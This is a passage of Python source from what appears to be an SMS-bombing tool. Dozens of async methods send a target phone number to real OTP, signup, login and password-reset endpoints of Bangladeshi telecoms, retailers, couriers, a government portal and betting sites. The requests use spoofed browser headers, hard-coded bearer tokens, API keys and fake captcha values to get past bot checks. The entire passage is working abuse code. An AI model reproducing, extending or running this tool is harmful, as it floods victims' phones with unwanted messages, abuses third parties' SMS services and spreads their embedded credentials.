            body_data={'mobileNo': '{phone}', 'countrycode': '+880', 'login': '1', 'json': '1', 'action': 'digits_check_mob'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_76(self):
        url = "https://www.robi.com.bd/en/v1"
        return await self._execute_dex_api(
            'API78 - Robi Web OTP',
            url,
            method='POST',
            headers={'Accept': 'text/x-component', 'Content-Type': 'text/plain;charset=UTF-8'},
            body_type='JSON',
            body_data=None,
            body_json='[{"msisdn":"{phone}"}]',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_77(self):
        url = "https://offers.sindabad.com/api/mobile-otp"
        return await self._execute_dex_api(
            'API79 - Sindabad Offers OTP v2',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer MTY3cHlkNjkycGwzYmI0emszMmsyaXpwa3R0NjI2Mm52YXNpbmRhYmFkY29tbW96aWxsYTUwIHdpbmRvd3MgbnQgMTAwIHdpbjY0IHg2NCBhcHBsZXdlYmtpdDUzNzM2IGtodG1sIGxpa2UgZ2Vja28gY2hyb21lMTUwMDAwIHNhZmFyaTUzNzM2YmFuZG9yYjdkZTUxODY1MjAxYjRjZTZkNjExMjRiNDk3YmEwODM=', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://sindabad.com', 'pragma': 'no-cache', 'referer': 'https://sindabad.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"key":"b7de51865201b4ce6d61124b497ba083","mobile":"{phone}"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_78(self):
        url = "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp"
        return await self._execute_dex_api(
            'API80 - GP FI FWA OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'phone': '{phone}', 'email': '', 'language': 'en'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_79(self):
        url = "https://api.kabbik.com/v1/auth/otpnew2"
        return await self._execute_dex_api(
            'API81 - Kabbik OTP v2',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoiMjgyMCIsInJvbGUiOjEsImlhdCI6MTY2NTc0NjIyNX0.dSY47sipaGTI_OtsysFWw_kaKZKWHWRtp4vklstVgVc'},
            body_type='JSON',
            body_data=None,
            body_json='{"msisdn":"{phone}","currentTimeLong":{timestamp},"passKey":"GmIRDFRrRyoeLRYq"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_80(self):
        url = "https://otp-backend.fly.dev/api/otp/send"
        return await self._execute_dex_api(
            'API82 - Sundora OTP Backend',
            url,
            method='POST',
            headers={'accept': '*/*', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'phoneNumber': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_81(self):
        url = "https://waltonplaza.com.bd/api/auth/otp/create"
        return await self._execute_dex_api(
            'API83 - Walton Plaza OTP v2',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://waltonplaza.com.bd', 'pragma': 'no-cache', 'referer': 'https://waltonplaza.com.bd/auth/phone-login', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"auth":{"countryCode":"880","deviceUuid":"38a2bdf0-7ddd-11f1-b12c-7fd5fd013b20","phone":"{phone}","type":"LOGIN"},"captchaToken":"no recapcha","score":"score-387e1ef0-7ddd-11f1-b013-279b2662a653"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_82(self):
        url = "https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json"
        return await self._execute_dex_api(
            'API84 - BTCL MyBTCL Register',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'phoneNbr': '{phone}', 'email': '', 'OTPType': 1, 'userName': ''},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_83(self):
        url = "https://mybtcl.btcl.gov.bd/api/bcare/anonym/sendOTP.json"
        return await self._execute_dex_api(
            'API85 - BTCL MyBTCL Bcare',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'phoneNbr': '{phone}', 'email': '', 'OTPType': 1, 'userName': ''},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_84(self):
        url = "https://backoffice.ecourier.com.bd/api/web/individual-send-otp?mobile={phone}"
        return await self._execute_dex_api(
            'API151 - eCourier Individual OTP (curl headers)',
            url,
            method='GET',
            headers={'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9,bn;q=0.8', 'Origin': 'https://ecourier.com.bd', 'Referer': 'https://ecourier.com.bd/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/124.0.0.0'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_85(self):
        url = "https://api-merchant.carrybee.com/api/v2/merchant/register"
        return await self._execute_dex_api(
            'API87 - Carrybee Merchant Register',
            url,
            method='POST',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://merchant.carrybee.com', 'pragma': 'no-cache', 'referer': 'https://merchant.carrybee.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"name":"{randomName}","phone_number":"{phone}","business_name":"{randomName}"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_86(self):
        url = "https://api-merchant.carrybee.com/api/v2/forget-password"
        return await self._execute_dex_api(
            'API88 - Carrybee Forget Password',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'phone': '+880{phone}'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_87(self):
        url = "https://api.cartup.com/customer/api/v1/customer/auth/new-onboard/signup"
        return await self._execute_dex_api(
            'API89 - CartUp Signup',
            url,
            method='POST',
            headers={'accept': '*/*', 'content-type': 'application/json; charset=utf-8'},
            body_type='JSON',
            body_data={'email_or_phone': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_88(self):
        url = "https://easyfashion.com.bd/wp-admin/admin-ajax.php"
        return await self._execute_dex_api(
            'API90 - EasyFashion Digits OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'x-requested-with': 'XMLHttpRequest'},
            body_type='FORM_DATA',
            body_data={'action': 'digits_check_mob', 'countrycode': '+880', 'mobileNo': '{phone}', 'login': '2', 'digits': '1', 'json': '1'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_89(self):
        url = "https://prod.saralifestyle.com/api/Master/SendTokenV1"
        return await self._execute_dex_api(
            'API91 - Sara Lifestyle OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'userContactNo': '{phone}', 'userType': 'customer', 'actionFor': 'r'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_90(self):
        url = "https://storeapi.electronicsbangladesh.com/api/auth/send-otp-for-login"
        return await self._execute_dex_api(
            'API92 - Electronics Bangladesh OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'loginType': 'phone', 'mobile_number': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_91(self):
        url = "https://api.ecommerce.esquireelectronicsltd.com/api/user/check-user-for-registration"
        return await self._execute_dex_api(
            'API93 - Esquire Electronics Check User',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'username': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_92(self):
        url = "https://admin.shebaelectronics.co/api/customer/register/send-otp"
        return await self._execute_dex_api(
            'API94 - Sheba Electronics OTP',
            url,
            method='POST',
            headers={'Accept': 'application/json', 'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Cache-Control': 'no-cache', 'Content-Type': 'application/json', 'Origin': 'https://shebaelectronics.co', 'Pragma': 'no-cache', 'Referer': 'https://shebaelectronics.co/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone_number":"{phone}","api_key":"4s1df11sdf1sdf1sdf1"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_93(self):
        url = "https://www.sumashtech.com/api/send-otp"
        return await self._execute_dex_api(
            'API95 - Sumash Tech OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'username': '{phone}', 'purpose': 'registration', 'channel': 'SMS'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_94(self):
        url = "https://api.volthbd.com/api/v1/auth/registrations"
        return await self._execute_dex_api(
            'API96 - VolthBD Registration',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer %changeMyMindsaYOUss<>/', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://volthbd.com', 'pragma': 'no-cache', 'referer': 'https://volthbd.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"firstName":"{randomName}","phoneNumber":"{phone}","password":"Rakib12345","affiliateRef":null}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_95(self):
        url = "https://ecom.rangs.com.bd/send-otp-code"
        return await self._execute_dex_api(
            'API97 - Rangs Shop OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data={'mobile': '+880{phone}', 'type': 1, 'hash': '0c60c9dce25f6414777e0ae1c1588e144a43bfda0a6b5afe62d8db2a83bd0de0'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_96(self):
        url = "https://api.eyecon-app.com/app/cli_auth/gettransport?cv=vc_510_vn_4.0.510_a&cli=88{phone}&reg_id=flycT4-STvehHQq5O2pTcE%3AAPA91bEpVMgtLmd4vxYZn2jSUH7_Stvvp_4Ui19ibI15gcjVJ7G9Vg5fxAW_MWy6bFtw_I67lPVJzJejjACOEBYVW_ww2_RghRxuHqGZxetBbUzt-8uB7HfKx4MM25P7WbZhn0QzGQu6&installer_name=manually+or+unknown+source&n_sims=2&is_sms_sending_available=true&is_whatsapp_installed=true&device_id=473e9a981fddd587&time_zone=Asia%2FDhaka&device_manu=Xiaomi&device_model=Redmi+Note+7+Pro"
        return await self._execute_dex_api(
            'API98 - Eyecon App Transport',
            url,
            method='GET',
            headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36', 'accept-charset': 'UTF-8', 'content-type': 'application/x-www-form-urlencoded; charset=utf-8', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_97(self):
        url = "https://visionemporiumbd.com/"
        return await self._execute_dex_api(
            'API99 - Vision Emporium Register',
            url,
            method='POST',
            headers={'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'content-type': 'multipart/form-data'},
            body_type='MULTIPART',
            body_data={'user_data[firstname]': 'User', 'user_data[lastname]': 'Test', 'user_data[phone]': '+880{phone}', 'user_data[email]': 'user{phone}@gmail.com', 'user_data[password1]': 'Password@123', 'user_data[password2]': 'Password@123'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_98(self):
        url = "https://www.basa18.com/wps/v2/verification/sms/send"
        return await self._execute_dex_api(
            'API100 - BASA18 SMS',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/javascript, */*; q=0.01', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobileNum":"{phone}","operationType":5,"countryDialingCode":null}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_99(self):
        url = "https://www.pkluck2.com/wps/verification/sms/register"
        return await self._execute_dex_api(
            'API101 - PKLuck Register',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'countryDialingCode': '880', 'mobileNo': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_100(self):
        url = "https://www.pkluck2.com/wps/verification/sms/noLogin"
        return await self._execute_dex_api(
            'API102 - PKLuck NoLogin OTP',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'mobileNum': '{phone}', 'countryDialingCode': '880'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_101(self):
        url = "https://www.8mbets.net/api/register/verify"
        return await self._execute_dex_api(
            'API103 - 8MBets Register',
            url,
            method='POST',
            headers={'Accept': 'application/json', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"username":"user{phone}","email":"","mobileno":"{phone}","new_password":"Password@123","confirm_new_password":"Password@123","currency":"BDT","language":"bn","langCountry":"bn-bd"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_102(self):
        url = "https://www.8mbets.net/api/user/new-mobile-request"
        return await self._execute_dex_api(
            'API104 - 8MBets New Mobile Request',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"type":"verify-mobile","username":"user{phone}","language":"bn","langCountry":"bn-bd"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_103(self):
        url = "https://www.8mbets.net/api/user/request-forget-tac"
        return await self._execute_dex_api(
            'API105 - 8MBets Forget TAC',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"type":"forget","method":"mobileno","value":"880{phone}","key":"mobileno","language":"bn","langCountry":"bn-bd"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_104(self):
        url = "https://www.jayabaji3.com/api/register/confirm"
        return await self._execute_dex_api(
            'API106 - Jayabaji Register',
            url,
            method='POST',
            headers={'Accept': 'application/json', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobileno":"{phone}","username":"user{phone}","firstname":"","new_password":"Password@123","confirm_new_password":"Password@123","country_code":"880","country":"BD","currency":"BDT","ref":"","language":"en","langCountry":"en-bd"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_105(self):
        url = "https://www.jayabaji3.com/api/user/new-mobile-request"
        return await self._execute_dex_api(
            'API107 - Jayabaji New Mobile Request',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"type":"verify-mobile","username":"user{phone}","language":"en","langCountry":"en-bd"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_106(self):
        url = "https://www.jayabaji3.com/api/user/request-login-tac"
        return await self._execute_dex_api(
            'API108 - Jayabaji Login TAC',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"uname":"880{phone}","sendType":"mobile","country_code":"880","currency":"BDT","mobileno":"{phone}","language":"en","langCountry":"en-bd"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_107(self):
        url = "http://103.4.145.86:8096/api/app/v1/otp/send"
        return await self._execute_dex_api(
            'API109 - Local OTP Send (103.4.145.86)',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"msisdn":"{phone}"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_108(self):
        url = "https://cms.surveylancer.com/api/app/v1/user/otp-send"
        return await self._execute_dex_api(
            'API110 - SurveyLancer OTP Send',
            url,
            method='POST',
            headers={'Authorization': 'Bearer eyJpdiI6InhRamtLSGxhOXVDV2daayt3ejk0NVE9PSIsInZhbHVlIjoic2VzcVVSTEhiUmNrVTU2NngzRmthOForYUZKYUxYZVwvdjFRS1wvRDlKY3JJbHhKUGo5cFZ2ektBRzV6UzllWWVlZU9MT3M5XC9MaURRcnROZ2NzMmQ5SVE9PSIsIm1hYyI6IjhhZWJkYzE4ZTQ2MDM3NDM2MWE0ZmU4YWUzNjkwNTk4NjI3ZDY1YTNmMjg5MTU3NmNiYWE4NmJjY2VjYWMxZjkifQ==', 'Content-Type': 'application/json; charset=UTF-8', 'Accept': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"otp_code":"","token":"eyJpdiI6InhRamtLSGxhOXVDV2daayt3ejk0NVE9PSIsInZhbHVlIjoic2VzcVVSTEhiUmNrVTU2NngzRmthOForYUZKYUxYZVwvdjFRS1wvRDlKY3JJbHhKUGo5cFZ2ektBRzV6UzllWWVlZU9MT3M5XC9MaURRcnROZ2NzMmQ5SVE9PSIsIm1hYyI6IjhhZWJkYzE4ZTQ2MDM3NDM2MWE0ZmU4YWUzNjkwNTk4NjI3ZDY1YTNmMjg5MTU3NmNiYWE4NmJjY2VjYWMxZjkifQ==","user_mobile":"{phone}","user_role":"surveyer"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_109(self):
        url = "https://api.sparkchat.net/api/v1/auth/signin"
        return await self._execute_dex_api(
            'API111 - SparkChat Signin',
            url,
            method='POST',
            headers={'Content-Type': 'application/json; charset=UTF-8', 'Accept': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"channel":"android","device_id":"6afe52c28f0b051f","device_name":"Google[sdk_gphone64_x86_64]","login_status":true,"mobile":"{phone}","otp":"","trusted_device":true}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_110(self):
        url = "https://ali2bd-api.service.moveon.global/api/consumer/v1/auth/login"
        return await self._execute_dex_api(
            'API112 - Ali2BD Login',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'content-type': 'application/json', 'origin': 'https://ali2bd.com', 'referer': 'https://ali2bd.com/', 'x-turnstile-response': '1.qREWZ1oGsuEL0BtpNNPah1YLxrq2DCC-LtWZwiH9jd9ihY9ezRvoTzX_8cyaq-rdDKOjFHFqQ6jMOA2ozddQ8jd9jsKKZlPHmaE1LTEZxxCSO8cLcD2bhwKQMJb0G_cnV-CcQl2KJgxr25QJZtqs3K8ug8FImHLAmix4_t46LgRW6YJr9kW05AcONjIu103A4lLdp1RAO5GlJzxeZg940CaDVxDafkm5Jy71-DP4sRqv2_cLzORkQnugiAGfcRuBasyMu8P-0poMPPRNowF4Ydw0P8O1UMcfIqQHLjp6nKucdCs_zogQxnIA3lYSV627aw19sDc3DUORT45mmxGvp7WQLFaAOv4gMy9EVUMoCbEtEiVaVe0Mk9FvbKQoyxfwVqRvt1VsSUZPbtc7xYfnQviGSodXX9WObpbGDziMCWk.B5kMjRN7b38cOi2Olx4STw.92e067aa3fc620e46ab532c17e90fe2ec245cfe2aab4d3bc8cf14d07e715e759'},
            body_type='JSON',
            body_data=None,
            body_json='{"username":"+880{phone}"}',
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_111(self):
        url = "https://api.bdkepler.com/api_middleware-0.0.1-RELEASE/registration-generate-otp"
        return await self._execute_dex_api(
            'API113 - BD Kepler Registration OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"deviceId":"7dtdhid45c0f0901","deviceInfo":{"deviceInfoSignature":"D0923F3GDHJXJDTIHFDTIGGHURHFATI7605A3FA","deviceId":"7d8b0agi0g0f0901","firebaseDeviceToken":"","manufacturer":"MI","modelName":"NOTE 10","osFirmWireBuild":"","osName":"Android","osVersion":"10","rootDevice":0},"operator":"Gp","walletNumber":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_112(self):
        url = "https://www.daktare.com/login/mobile"
        return await self._execute_dex_api(
            'API114 - Daktare Mobile',
            url,
            method='POST',
            headers={'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Cache-Control': 'no-cache', 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'Origin': 'https://www.daktare.com', 'Pragma': 'no-cache', 'Referer': 'https://www.daktare.com/signin', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'X-CSRF-TOKEN': 'EKnyz1RPtJ1UT4i3f7MRYRJMQQo3QyIe2JykbmlD', 'X-Requested-With': 'XMLHttpRequest'},
            body_type='FORM_DATA',
            body_data={'mobile': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_113(self):
        url = "https://api.garibookadmin.com/api/v4/user/login"
        return await self._execute_dex_api(
            'API115 - Garibook v4 Login',
            url,
            method='POST',
            headers={'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Cache-Control': 'no-cache', 'Origin': 'https://garibook.com', 'Pragma': 'no-cache', 'Referer': 'https://garibook.com/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'accept': 'application/json', 'content-type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile":"{phone}","recaptcha_token":"garibookcaptcha","channel":"web"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_114(self):
        url = "https://api.hishabpati.com/api/v1/merchant/register/otp/v2"
        return await self._execute_dex_api(
            'API116 - Hishabpati Merchant Register OTP v2',
            url,
            method='POST',
            headers={'Referer': 'https://app.hishabpati.com/', 'accept-language': 'bn', 'otp-key': 'G7uENXsvdFG+50Sp7ijE4TgFXLBTZmb7PkUx6cqrOmZHR1W3SNeRf2Xt0odYPj2IqH0lz04E+wDA655A+NK6tyVzFv6Qg+EDg0SD38GD7M4olP0MjHoRvnSlp/vyzZ1lymD6JH0eHDLGC6xX4AS51X7kDZWe2OdBjY/z9+ucEWSkLmZHBMSixJnDpiusVtwqd7+qux5e6YRKdD779//cDUjY4qukv7zYDkDZi8yPalmLdaasRMC677kbIEjECSBq/wdOtpx+a4MqweoS/Fwxoyr6+IBx3EnVghsguAKNV8EK4cMrtNYN4jGgrfONNJksb9nVgTwS4Sp2hkhgLWFm/A==', 'Access-Control-Allow-Origin': '*', 'Web-Version': '2.7.3', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"business_name":"{randomName}","first_name":"{randomName}","last_name":"{randomName}","phone_number":"{phone}","referral_code":""}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_115(self):
        url = "https://api.toybox.live/bdapps_handler.php"
        return await self._execute_dex_api(
            'API117 - Toybox BDApps Handler',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'Origin': 'https://bd.toybox.live', 'Referer': 'https://bd.toybox.live/'},
            body_type='JSON',
            body_data=None,
            body_json='{"Operation":"CreateSubscription","MobileNumber":"{phone}","PackageID":100,"Secret":"HJKX71%UHYHa"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_116(self):
        url = "https://api.win2gain.com/api/Users/IsUserLogin?msisdn={phone}"
        return await self._execute_dex_api(
            'API118 - Win2Gain IsUserLogin',
            url,
            method='GET',
            headers={'accept': 'application/json, text/plain, */*', 'origin': 'https://win2gain.com', 'referer': 'https://win2gain.com/', 'sourceplatform': 'web'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_117(self):
        url = "https://api.win2gain.com/api/Users/RequestOtp?msisdn={phone}&otpEvent=SignUp"
        return await self._execute_dex_api(
            'API119 - Win2Gain RequestOtp',
            url,
            method='GET',
            headers={'accept': 'application/json, text/plain, */*', 'origin': 'https://win2gain.com', 'referer': 'https://win2gain.com/', 'sourceplatform': 'web'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_118(self):
        url = "https://frontendapi.kireibd.com/api/v2/send-login-otp"
        return await self._execute_dex_api(
            'API120 - KireiBD Send Login OTP (frontendapi)',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://kireibd.com', 'pragma': 'no-cache', 'referer': 'https://kireibd.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-requested-with': 'XMLHttpRequest'},
            body_type='JSON',
            body_data=None,
            body_json='{"email":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_119(self):
        url = "https://banglaflix.com.bd/signin/signupsubmit"
        return await self._execute_dex_api(
            'API121 - Banglaflix Signup',
            url,
            method='POST',
            headers={'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Cache-Control': 'no-cache', 'Content-Type': 'application/x-www-form-urlencoded', 'Origin': 'https://banglaflix.com.bd', 'Pragma': 'no-cache', 'Referer': 'https://banglaflix.com.bd/signin/signupsubmit', 'Sec-Fetch-User': '?1', 'Upgrade-Insecure-Requests': '1', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='FORM_DATA',
            body_data={'msisdn-signup': '{phone}', 'register-submit': 'Sign Up'},
            body_json=None,
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_120(self):
        url = "https://api.binge.buzz/api/v4/auth/otp/send"
        return await self._execute_dex_api(
            'API122 - Binge Buzz OTP Send',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'content-type': 'application/json', 'authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJrcnFqSTNKWGZ0V0hmZFNSRm12WGNXYkNiM2gxIiwicGhvbmUiOm51bGwsInN0YXR1cyI6ImZyZWUiLCJleHBpcmVzQXQiOm51bGwsImlzQW5vbiI6dHJ1ZSwibWlncmF0ZWQiOnRydWUsImlhdCI6MTc3NjU1MjUxNSwiZXhwIjoxNzgwMTUyNTE1fQ.JKjjpIhNkc3KPyqD7lWSHTDPKzWat5FB8_-TVPvut4M', 'origin': 'https://binge.buzz', 'referer': 'https://binge.buzz/login', 'x-platform': 'web'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"+880{phone}"}',
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_121(self):
        url = "https://admin.china2bd.com.bd/api/send-otp/"
        return await self._execute_dex_api(
            'API123 - China2BD Send OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'content-type': 'application/json', 'origin': 'https://china2bd.com.bd', 'referer': 'https://china2bd.com.bd/'},
            body_type='JSON',
            body_data=None,
            body_json='{"email":"{phone}","regi":true}',
